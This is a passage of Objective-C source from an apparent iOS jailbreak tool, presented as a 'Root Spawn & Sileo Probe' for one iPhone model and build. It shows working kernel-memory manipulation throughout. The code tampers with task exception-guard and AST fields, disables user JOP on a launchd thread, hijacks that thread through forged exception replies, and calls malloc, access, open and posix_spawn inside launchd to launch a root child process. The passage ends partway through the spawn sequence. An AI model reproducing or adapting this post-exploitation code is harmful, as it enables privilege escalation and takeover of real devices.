            uint64_t relVal2 = (origMutexQ & 0xffffffff00000000ULL) | kKPRMutexReleaseFlag;
            KPRWriteQwordExact(mutexDataAddr, relVal2);
            if (dummyPort) {
                thread_set_exception_ports(dummyPort, 0, exPort,
                    kKPRExcBehavior, ARM_THREAD_STATE64);
            }
        }
        fakeMutexSet = NO;
        if (KPRRead64(mutexDataAddr, &mNowQ)) {
            mutexOwnerZero = ((mNowQ & 0x0fffffffULL) == 0);
        }
    }

    if (callStarted && !callParked && !finished && !mutexOwnerZero) {
        // Give a running/sleeping syscall thread one short window to return.
        KPRExcMsg late;
        if (callMon && KPRWaitException(callMon, &late, 1500)) {
            callParked = YES;
        }
        if (KPRRead64(mutexDataAddr, &mNowQ)) {
            mutexOwnerZero = ((mNowQ & 0x0fffffffULL) == 0);
        }
    }

    BOOL callSafeToTerminate = (!callStarted ||
        (!replySent && callParked) || finished || (callParked && mutexOwnerZero));

    if (callPort != MACH_PORT_NULL) {
        if (callSafeToTerminate) {
            thread_terminate(callPort);
            KPRStartPortServerOnce(callMon, NO, NULL, 0);
        } else {
            unsafeKeepAlive = YES;
            result = NO;
            if (outUnsafe) *outUnsafe = YES;
            gKPRUnsafeInstall = YES;
            [report appendString:@"  install: WARN callThread retained alive (no terminate; server on callMon)\n"];
            KPRStartPortServerOnce(callMon, NO, NULL, 0);
        }
    }

    if (dummyPort != MACH_PORT_NULL && !unsafeKeepAlive && dummyThread) {
        uint64_t dm = 0;
        if (!KPRRead64(dummyThread + kKPRThreadMutexDataOff, &dm) ||
            (dm & 0x0fffffffULL) == 0) {
            thread_terminate(dummyPort);
        }
    }
    return result;
}

static BOOL KPRInjectGuard(KPRSession *s, NSMutableString *report) {
    uint64_t guardAddr = s->task + kKPRTaskExcGuardOff;
    uint64_t guardBase = guardAddr & ~7ULL;
    unsigned guardShift = (unsigned)((guardAddr & 7ULL) * 8ULL);
    uint64_t origGuardQ = 0;
    if (!KPRRead64(guardBase, &origGuardQ)) {
        [report appendString:@"  guard: task_exc_guard qword read failed\n"];
        return NO;
    }
    s->guardBase = guardBase;
    s->originalGuardWord = origGuardQ;

    uint32_t guard32 = (uint32_t)((origGuardQ >> guardShift) & 0xffffffffULL);
    uint32_t deliver = (guard32 & ~(kKPRMPCorpse | kKPRMPFatal)) | kKPRMPDeliver;
    uint64_t qmask = (0xffffffffULL << guardShift);
    uint64_t deliverQ = (origGuardQ & ~qmask) | ((uint64_t)deliver << guardShift);

    // Drop MP_CORPSE/MP_FATAL for the session window so launchd never spawns a
    // corpse fork or treats the injected guard as fatal. Restored in stop/cleanup.
    if (!KPRWriteQwordExact(guardBase, deliverQ)) {
        [report appendString:@"  guard: task_exc_guard write failed\n"];
        return NO;
    }

    uint64_t guardCode = (kKPRGuardTypeMachPort << 61) |
        (kKPRGuardExcInvalidRight << 32) | 0xf503ULL;
    uint64_t machInfo = ((uint64_t)kKPRExcGuard << 32) | (uint64_t)kKPROSReasonGuard;

    BOOL wc = KPRWriteQwordExact(s->thread + kKPRThreadExcCodeOff, guardCode);
    BOOL ws = KPRWriteQwordExact(s->thread + kKPRThreadExcSubcodeOff, 0);
    BOOL wo = KPRWriteQwordExact(s->thread + kKPRThreadExcOSReasonOff, machInfo);
    [report appendFormat:@"  guard: taskGuard orig=0x%llx new=0x%llx fields w=%d/%d/%d code=0x%llx\n",
     (unsigned long long)origGuardQ, (unsigned long long)deliverQ,
     wc, ws, wo, (unsigned long long)guardCode];
    if (!wc || !ws || !wo) {
        KPRWriteQwordExact(guardBase, origGuardQ);
        [report appendString:@"  guard: mach_exc field write failed (guard word restored)\n"];
        return NO;
    }

    uint64_t astAddr = s->thread + kKPRThreadASTOff;
    uint64_t astBase = astAddr & ~7ULL;
    unsigned astShift = (unsigned)((astAddr & 7ULL) * 8ULL);
    uint64_t astQ = 0;
    if (!KPRRead64(astBase, &astQ) || !KPRWriteAllowed(astBase, 8)) {
        KPRWriteQwordExact(guardBase, origGuardQ);
        return NO;
    }
    uint64_t astNq = astQ | ((uint64_t)kKPRASTMachException << astShift);
    int astR = krw_kmax64(astBase, astNq);

    BOOL kicked = NO;
    uint64_t cpuData = KPRReadKObjPtr(s->thread + kKPRThreadCPUDataOff);
    uint64_t pendBase = 0;
    for (int i = 0; i < 10 && !kicked; i++) {
        if (!cpuData) cpuData = KPRReadKObjPtr(s->thread + kKPRThreadCPUDataOff);
        uint64_t active = cpuData ? KPRReadKObjPtr(cpuData + 0x30) : 0;
        if (cpuData && active == s->thread) {
            uint64_t pendAddr = cpuData + 0x4c;
            pendBase = pendAddr & ~7ULL;
            unsigned pendShift = (unsigned)((pendAddr & 7ULL) * 8ULL);
            uint64_t pendQ = 0;
            if (KPRRead64(pendBase, &pendQ) && KPRWriteAllowed(pendBase, 8)) {
                uint64_t pendNq = pendQ | ((uint64_t)kKPRASTMachException << pendShift);
                int pr = krw_kmax64(pendBase, pendNq);
                kicked = (pr == KRWStatusOK);
            }
            break;
        }
        usleep(5000);
    }
    [report appendFormat:@"  guard: ast max r=%d cpu=0x%llx pendBase=0x%llx kicked=%d\n",
     astR, (unsigned long long)cpuData, (unsigned long long)pendBase, kicked];
    // After AST was attempted, always go to the exception wait; delivery on our
    // port is the authoritative success signal.
    return YES;
}

static BOOL KPRSessionStart(KPRSession *s, uint64_t thread, uint64_t tro,
                            uint64_t task, uint64_t slide, uint64_t selfTask,
                            NSMutableString *report, const char *tag) {
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;

    if (!thread || !tro || !task || KPRTroForThread(thread) != tro) {
        [report appendFormat:@"  [%s] session pre-check failed\n", tag];
        return NO;
    }
    if (!KPRDisableUserJOP(thread, report)) {
        [report appendFormat:@"  [%s] disable_user_jop failed; aborting before guard\n", tag];
        return NO;
    }
    s->exPort = KPRCreateExceptionPort();
    if (!s->exPort) {
        [report appendFormat:@"  [%s] exception port create failed\n", tag];
        return NO;
    }

    BOOL unsafeInstall = NO;
    BOOL installed = KPRInstallActions(selfTask, thread, tro, slide, s->exPort,
                                       &unsafeInstall, report);
    [report appendFormat:@"  [%s] install result=%d unsafe=%d exPort=0x%x\n",
     tag, installed, unsafeInstall, s->exPort];
    if (!installed) {
        KPRSessionAttachServerOnce(s, NO, 0);
        return NO;
    }

    if (!KPRInjectGuard(s, report)) {
        KPRSessionAttachServerOnce(s, NO, 0);
        return NO;
    }

    [KPLog.shared appendFormat:@"[root] [%s] waiting first guard exception (10s timeout)...", tag];
    KPRExcMsg exc;
    if (!KPRWaitException(s->exPort, &exc, 10000)) {
        [report appendFormat:@"  [%s] guard exception timeout\n", tag];
        if (s->guardBase) KPRWriteQwordExact(s->guardBase, s->originalGuardWord);
        KPRSessionAttachServerOnce(s, NO, 0);
        return NO;
    }
    if (exc.exception != EXC_GUARD) {
        [report appendFormat:@"  [%s] unexpected first exception=%u code0=0x%llx code1=0x%llx; declining\n",
         tag, exc.exception, (unsigned long long)exc.codeFirst,
         (unsigned long long)exc.codeSecond];
        KPRSendReply(&exc, NULL, (uint32_t)KERN_FAILURE);
        if (s->guardBase) KPRWriteQwordExact(s->guardBase, s->originalGuardWord);
        KPRSessionAttachServerOnce(s, NO, 0);
        return NO;
    }

    s->original = exc.threadState;
    s->haveOriginal = YES;
    s->pending = exc;
    s->havePending = YES;
    [report appendFormat:@"  [%s] session ready (guard held): exc=%u pc=0x%llx lr=0x%llx sp=0x%llx flags=0x%x\n",
     tag, exc.exception, (unsigned long long)exc.threadState.__pc,
     (unsigned long long)exc.threadState.__lr,
     (unsigned long long)exc.threadState.__sp, exc.threadState.__flags];
    return YES;
}

static BOOL KPRSessionCall(KPRSession *s, uint64_t fn, const uint64_t *args,
                           int nargs, const uint64_t *data19, int ndata,
                           int timeoutMs, uint64_t *retOut,
                           NSMutableString *report, const char *label) {
    if (retOut) *retOut = 0;
    if (!s || !s->exPort || !KPRIsFnVA(fn)) return NO;
    if (!s->havePending) {
        if (!KPRWaitException(s->exPort, &s->pending, timeoutMs)) {
            [report appendFormat:@"  [%s] call %s: no pending exception\n", s->thread ? "rc" : "rc", label];
            return NO;
        }
        s->havePending = YES;
    }

    // Clear TH_IN_MACH_EXCEPTION before replying so thread_set_state_allowed
    // does not take the cross-task fatal thread-set-state guard branch.
    if (!KPRClearInMachException(s->thread, 3)) {
        [report appendFormat:@"  call %s: cannot clear TH_IN_MACH_EXCEPTION; holding pending\n", label];
        return NO;
    }

    KPRThreadState64 st = s->pending.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    st.__pc = fn;
    st.__lr = kKPRFakeLR;
    st.__flags = 0x1;

    KPRExcMsg held = s->pending;
    if (!KPRSendReply(&held, &st, 0)) {
        [report appendFormat:@"  call %s: reply send failed\n", label];
        return NO;
    }
    s->havePending = NO;

    KPRExcMsg exc2;
    if (!KPRWaitException(s->exPort, &exc2, timeoutMs)) {
        [report appendFormat:@"  call %s: fn=0x%llx timeout waiting return (deferred restore will handle)\n",
         label, (unsigned long long)fn];
        return NO;
    }
    s->pending = exc2;
    s->havePending = YES;
    uint64_t r = exc2.threadState.__x[0];
    if (retOut) *retOut = r;
    uint64_t pcLow = exc2.threadState.__pc & 0xffffffffffULL;
    BOOL clean = (pcLow == kKPRFakeLR) || (exc2.codeSecond == kKPRFakeLR);
    [report appendFormat:@"  call %s: fn=0x%llx ret=0x%llx (int=%d) pc=0x%llx clean=%d\n",
     label, (unsigned long long)fn, (unsigned long long)r,
     (int)KPRRetInt32(r), (unsigned long long)exc2.threadState.__pc, clean];
    return YES;
}

static BOOL KPRSessionStop(KPRSession *s, NSMutableString *report, const char *tag) {
    if (!s || !s->exPort) return NO;
    if (!s->havePending) {
        if (KPRWaitException(s->exPort, &s->pending, 5000)) {
            s->havePending = YES;
        }
    }
    if (!s->havePending) {
        if (s->guardBase) KPRWriteQwordExact(s->guardBase, s->originalGuardWord);
        if (s->haveOriginal) {
            KPRSessionAttachServerOnce(s, YES, 60000);
        } else {
            KPRSessionAttachServerOnce(s, NO, 0);
        }
        [report appendFormat:@"  [%s] stop: no pending exception; deferred restore/server armed\n", tag];
        return NO;
    }

    BOOL guardRestored = YES;
    if (s->guardBase != 0) {
        uint64_t curG = 0;
        if (!KPRRead64(s->guardBase, &curG) || curG != s->originalGuardWord) {
            guardRestored = KPRWriteQwordExact(s->guardBase, s->originalGuardWord);
        }
    }
    BOOL cleared = KPRClearInMachException(s->thread, 3);
    BOOL restoreOK = NO;
    if (cleared) {
        BOOL sent = KPRSendReply(&s->pending, &s->original, 0);
        s->havePending = NO;
        KPRExcMsg rep;
        if (KPRWaitException(s->exPort, &rep, 350)) {
            [report appendFormat:@"  [%s] restore repeat exception=%u pc=0x%llx; declining to chain\n",
             tag, rep.exception, (unsigned long long)rep.threadState.__pc];
            KPRSendReply(&rep, NULL, (uint32_t)KERN_FAILURE);
            restoreOK = NO;
        } else {
            restoreOK = sent;
        }
    } else {
        KPRSendReply(&s->pending, NULL, (uint32_t)KERN_FAILURE);
        s->havePending = NO;
        restoreOK = NO;
    }
    [report appendFormat:@"  [%s] restore clean=%d guardRestored=%d pc=0x%llx\n",
     tag, restoreOK, guardRestored, (unsigned long long)s->original.__pc];
    KPRSessionAttachServerOnce(s, NO, 0);
    return restoreOK;
}

static uint64_t KPRLocalSharedCacheSlide(void) {
    void *sym = dlsym(RTLD_DEFAULT, "getpid");
    uint64_t target = ((uint64_t)(uintptr_t)sym) & 0x7fffffffffULL;
    if (!target) return 0;
    uint32_t count = _dyld_image_count();
    for (uint32_t i = 0; i < count; i++) {
        const struct mach_header_64 *mh =
            (const struct mach_header_64 *)_dyld_get_image_header(i);
        if (!mh || mh->magic != MH_MAGIC_64 || mh->ncmds > 256) continue;
        intptr_t slide = _dyld_get_image_vmaddr_slide(i);
        const struct load_command *lc =
            (const struct load_command *)((const uint8_t *)mh + sizeof(*mh));
        for (uint32_t c = 0; c < mh->ncmds; c++) {
            if (!lc || lc->cmdsize < sizeof(struct load_command)) break;
            if (lc->cmd == LC_SEGMENT_64) {
                const struct segment_command_64 *seg =
                    (const struct segment_command_64 *)lc;
                uint64_t start = seg->vmaddr + (uint64_t)slide;
                if (target >= start && target < start + seg->vmsize) {
                    return (uint64_t)slide;
                }
            }
            lc = (const struct load_command *)((const uint8_t *)lc + lc->cmdsize);
        }
    }
    return 0;
}

static uint64_t KPRTargetFn(uint64_t localFn, int64_t adjust) {
    if (!localFn) return 0;
    uint64_t v = (uint64_t)((int64_t)localFn + adjust) & 0x7fffffffffULL;
    return v;
}

typedef struct {
    const char *path;
    uint32_t mode;          // 1 = X_OK, 0 = F_OK
    BOOL canSpawn;          // safe quick-exit CLI invocation allowed
    const char *arg1Key;    // "version" -> use versionOff, else NULL
    uint32_t off;
    int32_t accRet;
} KJPathItem;

@interface KPJailbreakSpawnModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end

@implementation KPJailbreakSpawnModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"stage3.jailbreak.root_spawn_probe";
        _title = @"Root Spawn & Sileo Probe";
        _subtitle = @"posix_spawn child from launchd uid=0 + bootstrap/Sileo prerequisites audit";
        _icon = @"hammer.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run";
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV6 · Root Spawn & Sileo Feasibility Probe ===\n"];

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    [report appendFormat:@"Device: %@ / %@ | pid=%d uid=%d euid=%d\n",
     machine, build, getpid(), getuid(), geteuid()];

    self.lastRunPassed = NO;
    self.statusSummary = @"Failed";

    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        self.statusSummary = @"Target mismatch (not 24A446)";
        [report appendString:@"VERDICT: TARGET_MISMATCH\n"];
        return report;
    }
    if (!krw_is_ready()) {
        self.statusSummary = @"KRW not ready";
        [report appendString:@"BLOCKED: KRW is not initialized. Tap 'KRW (Terminus)' first.\nVERDICT: KRW_NOT_READY\n"];
        return report;
    }

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    BOOL bulkActive = KPS3BeginBulkSession(report);
    if (!bulkActive) {
        self.statusSummary = @"Bulk session unavailable";
        [report appendString:@"VERDICT: BULK_SESSION_UNAVAILABLE\n"];
        return report;
    }

    NSString *verdict = @"SPAWN_PROBE_ABORT";
    NSString *summary = @"Aborted";

    @try {
        uint64_t roStart = 0, roEnd = 0;
        KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
        KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
        gKPRROZoneStart = roStart;
        gKPRROZoneEnd = roEnd;
        if (!roStart || roEnd <= roStart) {
            verdict = @"ROZONE_BOUNDS_FAIL";
            summary = @"RO-zone bounds read failed";
        } else {
            uint64_t selfProc = KPFindSelfProc24A446(slide, report);
            uint64_t selfTask = selfProc ? (selfProc + kKPRProcTaskOff) : 0;
            uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
            uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
            uint64_t taskPortKobj = selfTask ? KPRThreadByPort(selfTask, mach_task_self()) : 0;
            mach_port_t selfMach = mach_thread_self();
            uint64_t selfThreadKobj = selfTask ? KPRThreadByPort(selfTask, selfMach) : 0;
            KPRDeallocPort(selfMach);
            uint64_t selfTro = selfThreadKobj ? KPRTroForThread(selfThreadKobj) : 0;
            uint64_t selfTroTask = selfTro ? KPRReadKObjPtr(selfTro + kKPRTROTaskOff) : 0;
            BOOL layoutOK = (selfProc != 0 && selfTask != 0 && prTask == selfTask &&
                             taskPortKobj == selfTask && selfTro != 0 &&
                             selfTroTask == selfTask);
            [report appendFormat:@"preflight: layoutOK=%d selfTask=0x%llx\n",
             layoutOK, (unsigned long long)selfTask];

            if (!layoutOK) {
                verdict = @"PREFLIGHT_LAYOUT_FAIL";
                summary = @"Preflight layout mismatch (0 writes)";
            } else {
                uint64_t localScrSlide = KPRLocalSharedCacheSlide();
                uint32_t taskSharedOff = 0;
                if (localScrSlide && localScrSlide < 0x100000000ULL) {
                    uint8_t blob[0x200];
                    if (KPRReadBuf(selfTask + 0x500, blob, sizeof(blob))) {
                        for (size_t o = 0; o + 4 <= sizeof(blob); o += 4) {
                            uint32_t v = 0;
                            memcpy(&v, blob + o, 4);
                            if (v == (uint32_t)localScrSlide) {
                                taskSharedOff = (uint32_t)(0x500 + o);
                                break;
                            }
                        }
                    }
                }

                uint64_t launchdProc = KPS3FindProcByPid24A446(1, slide, report);
                uint64_t launchdTask = launchdProc ? (launchdProc + kKPRProcTaskOff) : 0;
                uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
                uint64_t lPrTask = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) : 0;
                uint32_t lPid = 0, lCredUid = UINT32_MAX;
                if (launchdProc) {
                    KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
                }
                uint64_t lUcred = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROUcredOffset) : 0;
                if (lUcred) KPRead32(lUcred + KP24A446UcredPosixOffset, &lCredUid);

                KPRThreadCandidate cands[8];
                memset(cands, 0, sizeof(cands));
                int nCands = 0;
                uint64_t listHead = launchdTask ? (launchdTask + kKPRTaskThreadsOff) : 0;
                uint64_t firstThr = launchdTask ? KPRReadKObjPtr(listHead) : 0;
                uint64_t curThr = firstThr;
                for (int i = 0; i < 8 && curThr && curThr != listHead; i++) {
                    if (!KPIsKernelPtr39(curThr)) break;
                    uint64_t tro = KPRTroForThread(curThr);
                    if (!tro) break;
                    uint64_t troTask = KPRReadKObjPtr(tro + kKPRTROTaskOff);
                    if (troTask != launchdTask) break;

                    KPRThreadCandidate c;
                    memset(&c, 0, sizeof(c));
                    c.thread = curThr;
                    c.tro = tro;
                    uint64_t optQ = 0, actPtr = 0;
                    if (!KPRRead64(curThr + kKPRThreadOptionsOff, &optQ)) break;
                    c.optionsQ = optQ;
                    KPRRead32(curThr + kKPRThreadCtIDOff, &c.ctid);
                    uint64_t rawAct = KPRReadKObjPtr(tro + kKPRTROExcActionsOff);
                    actPtr = rawAct;
                    c.actionsPtr = rawAct;
                    BOOL slotsEmpty = YES;
                    if (rawAct) {
                        uint64_t p1 = 0, p12 = 0;
                        BOOL r1 = KPRRead64(rawAct + 1 * 0x20, &p1);
                        BOOL r12 = KPRRead64(rawAct + 12 * 0x20, &p12);
                        slotsEmpty = r1 && r12 && p1 == 0 && p12 == 0;
                    }
                    c.clean = slotsEmpty && !(optQ & kKPRTHInMachException) && c.ctid != 0;
                    (void)actPtr;
                    if (nCands < 8) cands[nCands++] = c;

                    uint64_t nextThr = KPRReadKObjPtr(curThr + kKPRThreadTaskChainOff);
                    if (!nextThr || nextThr == curThr || nextThr == listHead ||
                        nextThr == firstThr) break;
                    curThr = nextThr;
                }

                int pick = -1;
                for (int i = 1; i < nCands; i++) {
                    if (cands[i].clean) { pick = i; break; }
                }
                if (pick < 0) {
                    for (int i = 0; i < nCands; i++) {
                        if (cands[i].clean) { pick = i; break; }
                    }
                }

                [report appendFormat:@"launchd: pid=%u ucredUid=%u cleanThreads=%d pick=%d\n",
                 lPid, lCredUid, (int)(pick >= 0), pick];

                if (!launchdProc || lPid != 1 || lPrTask != launchdTask || lCredUid != 0) {
                    verdict = @"LAUNCHD_PROC_VALIDATION_FAIL";
                    summary = @"launchd validation failed";
                } else if (pick < 0) {
                    verdict = @"NO_CLEAN_LAUNCHD_THREAD";
                    summary = @"No clean launchd thread available";
                } else {
                    int64_t fnAdjust = 0;
                    if (taskSharedOff && localScrSlide) {
                        uint32_t tScr = 0;
                        if (KPRRead32(launchdTask + taskSharedOff, &tScr) && tScr != 0) {
                            if (tScr != (uint32_t)localScrSlide && tScr < 0x10000000U) {
                                fnAdjust = (int64_t)tScr - (int64_t)(uint32_t)localScrSlide;
                            }
                        }
                    }

                    KPRSession ls;
                    if (!KPRSessionStart(&ls, cands[pick].thread, cands[pick].tro,
                                         launchdTask, slide, selfTask,
                                         report, "spawn-ld")) {
                        verdict = @"LAUNCHD_SESSION_START_FAIL";
                        summary = @"launchd session start failed";
                    } else {
                        uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
                        uint64_t memsetFn = KPRTargetFn(KPRFnAddr("memset"), fnAdjust);
                        uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
                        if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
                        uint64_t accessFn = KPRTargetFn(KPRFnAddr("access"), fnAdjust);
                        uint64_t openFn = KPRTargetFn(KPRFnAddr("open"), fnAdjust);
                        uint64_t readFn = KPRTargetFn(KPRFnAddr("read"), fnAdjust);
                        uint64_t closeFn = KPRTargetFn(KPRFnAddr("close"), fnAdjust);
                        uint64_t usleepFn = KPRTargetFn(KPRFnAddr("usleep"), fnAdjust);
                        uint64_t strstrFn = KPRTargetFn(KPRFnAddr("strstr"), fnAdjust);
                        uint64_t spawnFn = KPRTargetFn(KPRFnAddr("posix_spawn"), fnAdjust);
                        uint64_t faInitFn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_init"), fnAdjust);
                        uint64_t faDup2Fn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_adddup2"), fnAdjust);
                        uint64_t faDestFn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_destroy"), fnAdjust);

                        KJPathItem items[] = {
                            { "/usr/bin/id", 1, YES, NULL, 0, -999 },
                            { "/bin/id", 1, YES, NULL, 0, -999 },
                            { "/usr/bin/env", 1, YES, NULL, 0, -999 },
                            { "/usr/bin/uname", 1, YES, NULL, 0, -999 },
                            { "/usr/bin/true", 1, YES, NULL, 0, -999 },
                            { "/bin/true", 1, YES, NULL, 0, -999 },
                            { "/bin/launchctl", 1, YES, "version", 0, -999 },
                            { "/usr/bin/launchctl", 1, YES, "version", 0, -999 },
                            { "/var/jb", 0, NO, NULL, 0, -999 },
                            { "/private/preboot", 0, NO, NULL, 0, -999 },
                            { "/bin/sh", 1, NO, NULL, 0, -999 },
                            { "/usr/bin/dpkg", 1, NO, NULL, 0, -999 },
                            { "/usr/bin/apt", 1, NO, NULL, 0, -999 },
                            { "/usr/libexec/xpcproxy", 1, NO, NULL, 0, -999 },
                        };
                        const int nItems = (int)(sizeof(items) / sizeof(items[0]));

                        uint8_t strBuf[640];
                        memset(strBuf, 0, sizeof(strBuf));
                        size_t spOff = 0;
                        BOOL strFit = YES;
                        for (int i = 0; i < nItems; i++) {
                            size_t sl = strlen(items[i].path) + 1;
                            if (spOff + sl > sizeof(strBuf)) { strFit = NO; break; }
                            items[i].off = (uint32_t)spOff;
                            memcpy(strBuf + spOff, items[i].path, sl);
                            spOff += sl;
                        }
                        size_t outPathOff = spOff, versionOff = 0, uid0Off = 0, rootStrOff = 0;
                        if (strFit && spOff + 48 + 16 + 16 + 16 <= sizeof(strBuf)) {
                            const char *outPath = "/private/var/root/kp6_spawn_child.txt";
                            size_t ol = strlen(outPath) + 1;
                            outPathOff = spOff;
                            memcpy(strBuf + spOff, outPath, ol); spOff += ol;

                            versionOff = (uint32_t)spOff;
                            memcpy(strBuf + spOff, "version", sizeof("version")); spOff += sizeof("version");

                            uid0Off = spOff;
                            memcpy(strBuf + spOff, "uid=0", sizeof("uid=0")); spOff += sizeof("uid=0");

                            rootStrOff = spOff;
                            memcpy(strBuf + spOff, "root", sizeof("root")); spOff += sizeof("root");
                        } else {
                            strFit = NO;
                        }

                        int nStrChunks = (int)((spOff + kKPRSpillStride - 1) / kKPRSpillStride);
                        if (nStrChunks > 8) strFit = NO;

                        uint64_t lbuf = 0;
                        uint64_t ma[1] = { 0x4000 };
                        BOOL lmallocOK = KPRSessionCall(&ls, mallocFn, ma, 1,
                            NULL, 0, 6000, &lbuf, report, "sp.malloc") &&
                            KPRIsPlausibleUserPtr(lbuf);

                        BOOL planted = lmallocOK && strFit;
                        if (planted) {
                            uint64_t msArgs[3] = { lbuf, 0, 0x4000 };
                            uint64_t msRet = 0;
                            planted = KPRSessionCall(&ls, memsetFn, msArgs, 3,
                                NULL, 0, 6000, &msRet, report, "sp.memset_buf") && msRet == lbuf;
                        }
                        for (int i = 0; i < nStrChunks && planted; i++) {
                            uint64_t data[10];
                            uint64_t a1[1] = { lbuf + (uint64_t)i * kKPRSpillStride };
                            memcpy(data, strBuf + (size_t)i * kKPRSpillStride, sizeof(data));
                            uint64_t sret = 0;
                            planted = KPRSessionCall(&ls, setjmpFn, a1, 1,
                                data, 10, 6000, &sret, report, "sp.setjmp_str");
                        }

                        if (!planted) {
                            [report appendString:@"String table plant failed; skipping access/spawn steps.\n"];
                        } else {
                            [report appendString:@"\nACCESS TABLE (0 = OK, -1 = denied/missing):\n"];
                            BOOL accessLoopOK = YES;
                            for (int i = 0; i < nItems; i++) {
                                uint64_t aa[2] = { lbuf + items[i].off, items[i].mode };
                                uint64_t rr = 0;
                                BOOL aok = KPRSessionCall(&ls, accessFn, aa, 2,
                                    NULL, 0, 5000, &rr, report, "sp.access");
                                items[i].accRet = aok ? KPRRetInt32(rr) : -999;
                                [report appendFormat:@"  [%s] mode=%u -> %d\n",
                                 items[i].path, items[i].mode, items[i].accRet];
                                if (!aok) { accessLoopOK = NO; break; }
                            }

                            if (accessLoopOK) {
                                int bestIdx = -1;
                                for (int i = 0; i < nItems; i++) {
                                    if (items[i].canSpawn && items[i].accRet == 0) {
                                        bestIdx = i;
                                        break;
                                    }
                                }
                                [report appendFormat:@"Selected spawn candidate index=%d (%s)\n",
                                 bestIdx, bestIdx >= 0 ? items[bestIdx].path : "none"];

                                if (bestIdx < 0) {
                                    verdict = @"NO_SPAWN_CANDIDATE_BINARY";
                                    summary = @"No known CLI binary with X_OK found; access table saved";
                                } else {
                                    uint64_t lbufBase = lbuf;
                                    uint64_t pathAddr = lbufBase + items[bestIdx].off;
                                    uint64_t arg1Addr = items[bestIdx].arg1Key ? (lbufBase + versionOff) : 0;
                                    uint64_t argvAddr = lbufBase + 0x520;
                                    uint64_t envpAddr = lbufBase + 0x700;
                                    uint64_t pidOutAddr = lbufBase + 0x500;
                                    uint64_t faAddr = lbufBase + 0x510;
                                    uint64_t outPathAddr = lbufBase + outPathOff;
                                    uint64_t readBufAddr = lbufBase + 0x800;

                                    uint64_t argvData[10];
                                    memset(argvData, 0, sizeof(argvData));
                                    argvData[0] = pathAddr;
                                    argvData[1] = arg1Addr;
                                    uint64_t avArgs[1] = { argvAddr };
                                    uint64_t avRet = 0;
                                    BOOL argvOK = setjmpFn &&
                                        KPRSessionCall(&ls, setjmpFn, avArgs, 1,
                                            argvData, 10, 6000, &avRet, report, "sp.setjmp_argv");

                                    int32_t outFd = -1, faInitRet = -1, dup1Ret = -1, dup2Ret = -1;
                                    int32_t spRet = -999, cInt = -999, faDestRet = -999;
                                    BOOL spawnCalled = NO;
                                    int64_t nread = -1;
                                    BOOL uid0Found = NO, rootFound = NO;

                                    if (argvOK && openFn && closeFn) {
                                        uint64_t oa[3] = { outPathAddr, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 };
                                        uint64_t fdRaw = 0;
                                        if (KPRSessionCall(&ls, openFn, oa, 3, NULL, 0, 6000, &fdRaw, report, "sp.open_out")) {
                                            outFd = KPRRetInt32(fdRaw);
                                        }
                                        if (outFd >= 0 && faInitFn && faDup2Fn && faDestFn && spawnFn) {
                                            uint64_t ia[1] = { faAddr };
                                            uint64_t ir = 0;
                                            faInitRet = KPRSessionCall(&ls, faInitFn, ia, 1, NULL, 0, 6000, &ir, report, "sp.fa_init") ? KPRRetInt32(ir) : -1;

                                            uint64_t d1a[3] = { faAddr, (uint64_t)outFd, 1 };
                                            uint64_t d1r = 0;
                                            if (faInitRet == 0) {
                                                dup1Ret = KPRSessionCall(&ls, faDup2Fn, d1a, 3, NULL, 0, 6000, &d1r, report, "sp.fa_dup2_1") ? KPRRetInt32(d1r) : -1;
                                            }
                                            uint64_t d2a[3] = { faAddr, (uint64_t)outFd, 2 };
                                            uint64_t d2r = 0;
                                            if (dup1Ret == 0) {
                                                dup2Ret = KPRSessionCall(&ls, faDup2Fn, d2a, 3, NULL, 0, 6000, &d2r, report, "sp.fa_dup2_2") ? KPRRetInt32(d2r) : -1;
                                            }

                                            if (dup2Ret == 0) {
                                                uint64_t spArgs[6] = { pidOutAddr, pathAddr, faAddr, 0, argvAddr, envpAddr };
                                                uint64_t spRaw = 0;
                                                spawnCalled = KPRSessionCall(&ls, spawnFn, spArgs, 6, NULL, 0, 8000, &spRaw, report, "sp.posix_spawn");
                                                if (spawnCalled) spRet = KPRRetInt32(spRaw);
                                            }

                                            uint64_t faDa[1] = { faAddr };
                                            uint64_t faDr = 0;
                                            faDestRet = KPRSessionCall(&ls, faDestFn, faDa, 1, NULL, 0, 6000, &faDr, report, "sp.fa_destroy") ? KPRRetInt32(faDr) : -1;

